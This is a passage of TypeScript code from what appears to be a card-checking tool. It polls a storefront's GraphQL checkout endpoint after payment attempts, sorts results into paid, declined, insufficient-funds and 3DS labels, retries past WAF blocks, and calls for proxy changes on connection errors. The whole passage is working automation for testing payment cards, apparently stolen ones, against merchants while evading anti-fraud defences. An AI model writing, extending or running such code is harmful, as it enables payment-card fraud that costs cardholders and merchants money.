      } else if (lastServerDelay !== null) {
        await Bun.sleep((lastServerDelay + 0.1) * 1000);
      } else {
        await Bun.sleep(Math.min(700 + 250 * attempt, 2000));
      }

      let finalText = "";
      let status = 0;
      try {
        const response = await session.request(rawUrl, {
          method: "POST",
          headers: gqlHeaders,
          body: JSON.stringify(pollPayload),
        });
        status = response.status;
        finalText = await response.text();
      } catch {
        finalText = '{"errors":[{"message":"poll timeout"}]}';
      }
      if (status === 429) {
        await Bun.sleep(500);
        continue;
      }
      if (isWafBlock(finalText)) {
        await Bun.sleep(1500);
        continue;
      }
      let pj: Json;
      try {
        pj = asRecord(JSON.parse(finalText));
      } catch {
        if (looksLikeConnectionError(finalText)) {
          return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: reportTotal, currency };
        }
        if (isCaptchaRequired(finalText)) {
          return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
        }
        continue;
      }

      const rd = asRecord(asRecord(pj.data).receipt);
      if (rd.pollDelay !== null && rd.pollDelay !== undefined) {
        const parsed = Number(rd.pollDelay);
        if (Number.isFinite(parsed)) lastServerDelay = parsed / 1000;
      }
      const tn = asString(rd.__typename);
      if (tn === "ProcessedReceipt") {
        return { success: true, message: "ORDER_PAID", gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (tn === "FailedReceipt") {
        const err = asRecord(rd.processingError);
        let rawCode = asString(err.code) || "PAYMENT_FAILED";
        const msg = asString(err.messageUntranslated) || asString(err.message);
        if (msg.toLowerCase().includes("minimum payment amount")) {
          return { success: false, message: "BELOW_MERCHANT_MINIMUM", gateway: gatewayFinal, price: reportTotal, currency };
        }
        if (rawCode === "PAYMENTS_INSUFFICIENT_FUNDS") rawCode = "INSUFFICIENT_FUNDS";
        if (rawCode === "CAPTCHA_REQUIRED") rawCode = "CARD_DECLINED";
        return { success: false, message: rawCode, gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (tn === "ActionRequiredReceipt") {
        return { success: false, message: "3DS_REQUIRED", gateway: gatewayFinal, price: reportTotal, currency };
      }
      if (tn === "ProcessingReceipt" || tn === "WaitingReceipt") continue;

      if (Array.isArray(pj.errors) && pj.errors.length > 0) {
        let realErr = extractRealErrorFromText(finalText);
        if (!realErr) {
          for (const entry of pj.errors) {
            const error = asRecord(entry);
            const code = asString(asRecord(error.extensions).code);
            const message = asString(error.message);
            if (code && message) realErr = `${code}: ${message}`;
            else if (message && (message.toLowerCase().includes("declined") || message.toLowerCase().includes("card"))) realErr = message.slice(0, 120);
            else if (code) realErr = code;
          }
        }
        if (isCaptchaRequired(finalText) && Object.keys(rd).length === 0) {
          return { success: false, message: "CARD_DECLINED", gateway: gatewayFinal, price: reportTotal, currency };
        }
        return { success: false, message: realErr ?? "Poll GraphQL error", gateway: gatewayFinal, price: reportTotal, currency };
      }
    }
    return { success: true, message: "ORDER_SUBMITTED_POLL_TIMEOUT", gateway: gatewayFinal, price: reportTotal, currency };
  } catch (error) {
    const message = String((error as Error).message);
    if (looksLikeConnectionError(message)) {
      return { success: false, message: "Change Proxy", gateway: gatewayFinal, price: priceFallback, currency };
    }
    return { success: false, message: `Error Processing Card: ${message.slice(0, 120)}`, gateway: gatewayFinal, price: priceFallback, currency };
  }
}
